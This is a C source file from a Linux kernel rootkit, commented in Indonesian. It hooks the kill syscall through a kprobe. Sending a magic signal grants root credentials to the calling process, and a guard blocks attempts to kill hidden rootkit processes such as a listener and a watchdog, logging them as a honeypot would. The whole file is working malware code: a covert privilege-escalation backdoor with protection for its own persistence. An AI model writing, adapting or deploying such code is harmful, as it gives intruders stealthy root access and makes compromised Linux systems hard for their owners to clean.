/*
 * hook_kill.c — LPE via sinyal magic (kprobe pada __x64_sys_kill).
 *
 * Konsep (gaya bds "kill000" / Diamorphine "kill -64"):
 *   user menjalankan:  kill -s 63 1
 *   hook menangkap SEBELUM syscall dieksekusi:
 *     - grant root ke proses PEMANGGIL (current), BUKAN pid tujuan
 *     - ubah argumen jadi kill(pid, 0) -> ceksaja, tidak berbahaya
 *   -> pemanggil keluar dari syscall dengan uid=0, tanpa efek samping.
 *
 * x86_64:
 *   __x64_sys_kill(const struct pt_regs *regs) -> arg1 ada di regs->di
 *   di dalam pt_regs syscall itu: di = pid, si = sig
 */
#include <linux/kprobes.h>
#include <linux/cred.h>
#include <linux/sched.h>
#include <linux/pid.h>
#include <linux/rcupdate.h>
#include <linux/kernel.h>
#include "rkit.h"

/* auth owner (protect_p.c) — satu-satunya jalan kill proses tersembunyi */
int p6_owner(void);

/* tipe fungsi kernel yang dicari via resolver (tidak dipanggil langsung,
 * jadi tidak tergantung ekspor) */
typedef struct cred *(*rk_pkc_t)(struct task_struct *);
typedef int         (*rk_cc_t)(struct cred *);

static rk_pkc_t f_prepare_kernel_cred;
static rk_cc_t  f_commit_creds;
static struct task_struct *f_init_task;   /* &init_task via resolver */

/* KILL-GUARD: proteksi proses tersembunyi (listener/tailscaled/watchdog)
 * dari kill tanpa key. Systemd (manajemen unit resmi) & pemegang key
 * tetap boleh — root shell biasa TIDAK. Netralkan jadi kill(pid,0)
 * (cek saja, tanpa efek) + catat ke honeypot.
 * Cakup: kill(2) — jalur pkill/kill/systemctl; tgkill belum dihook. */
static void kill_guard(struct pt_regs *sregs)
{
	pid_t tpid = (pid_t)sregs->di;
	int sig = (int)sregs->si;
	char tcomm[TASK_COMM_LEN] = "";
	char ib[96];
	int hid = 0;
	struct task_struct *t;

	if (sig <= 0 || p6_owner())
		return;
	if (!strcmp(current->comm, "systemd"))
		return;
	if (tpid == -1) {
		/* broadcast: pasti mengenai proses tersembunyi */
		snprintf(ib, sizeof(ib), "sig=%d target=-1(broadcast) by=%s",
			 sig, current->comm);
		hp_log("BLOCK-KILL", ib);
		sregs->si = 0;
		return;
	}
	if (tpid <= 0)
		return;
	rcu_read_lock();
	{
		struct pid *sp = find_vpid(tpid);

		t = sp ? pid_task(sp, PIDTYPE_PID) : NULL;
	}
	if (t) {
		get_task_comm(tcomm, t);
		hid = rk_is_hidden_name(tcomm);
	}
	rcu_read_unlock();
	if (!hid)
		return;
	snprintf(ib, sizeof(ib), "sig=%d target=%d[%s] by=%s",
		 sig, (int)tpid, tcomm, current->comm);
	hp_log("BLOCK-KILL", ib);
	sregs->si = 0;
}

static int kill_pre(struct kprobe *kp, struct pt_regs *regs)
{
	struct pt_regs *sregs;

	(void)kp;
	sregs = (struct pt_regs *)regs->di;     /* arg1: pt_regs* syscall */
	if (!sregs)
		return 0;

	if (sregs->si == RK_LPE_SIG) {
		if (!f_commit_creds || !f_prepare_kernel_cred || !f_init_task) {
			f_prepare_kernel_cred =
				(rk_pkc_t)rk_lookup("prepare_kernel_cred");
			f_commit_creds =
				(rk_cc_t)rk_lookup("commit_creds");
			f_init_task =
				(struct task_struct *)rk_lookup("init_task");
		}
		if (f_commit_creds && f_prepare_kernel_cred && f_init_task) {
			/*
			 * CATATAN kernel6.8 (bukti: Server-June-7-2026,
			 * 6.8.0-151,2026-11-29): prepare_kernel_cred(NULL)
			 * MEMICU OOPS:
			 *   BUG: kernel NULL pointer dereference, address:0
			 *   RIP: prepare_kernel_cred+0x1d7 (Comm: sh)
			 * -> jalur argumen NULL tidak lagi aman di kernel baru.
			 * Perbaikan: berikan &init_task (symbol via resolver) —
			 * task valid yang selalu ada; kompatibel dari era lama
			 * s/d6.8. Guard hasil NULL: jangan commit_creds(NULL).
			 */
			struct cred *nc = f_prepare_kernel_cred(f_init_task);

			if (nc) {
				f_commit_creds(nc);
				/* ubah jadi kill(pid, 0): ceksaja, selamat */
				sregs->si = 0;
				pr_info("rkit: root diberikan ke pid %d\n",
					(int)current->pid);
			} else {
				pr_warn("rkit: prepare_kernel_cred gagal"
					" (hasil NULL) — LPE dibatalkan\n");
			}
		} else {
			pr_warn("rkit: symbol prepare_kernel_cred/"
				"commit_creds/init_task tak ditemukan\n");
		}
	} else if (sregs->si > 0) {
		/* proteksi proses tersembunyi dari kill tanpa key */
		kill_guard(sregs);
	}
	return 0;                              /*0 = lanjut ke fungsi asli */
}

static struct kprobe kp_kill = {
	.pre_handler = kill_pre,
	.symbol_name = "__x64_sys_kill",
};

int rk_kill_init(void)
{
	int ret = register_kprobe(&kp_kill);

	if (ret)
		pr_err("rkit: kill kprobe gagal (%d)\n", ret);
	else
		pr_info("rkit: hook kill aktif (sinyal %d = give root)\n",
			RK_LPE_SIG);
	return ret;
}

void rk_kill_exit(void)
{
	unregister_kprobe(&kp_kill);
	f_commit_creds = NULL;
	f_prepare_kernel_cred = NULL;
	f_init_task = NULL;
}
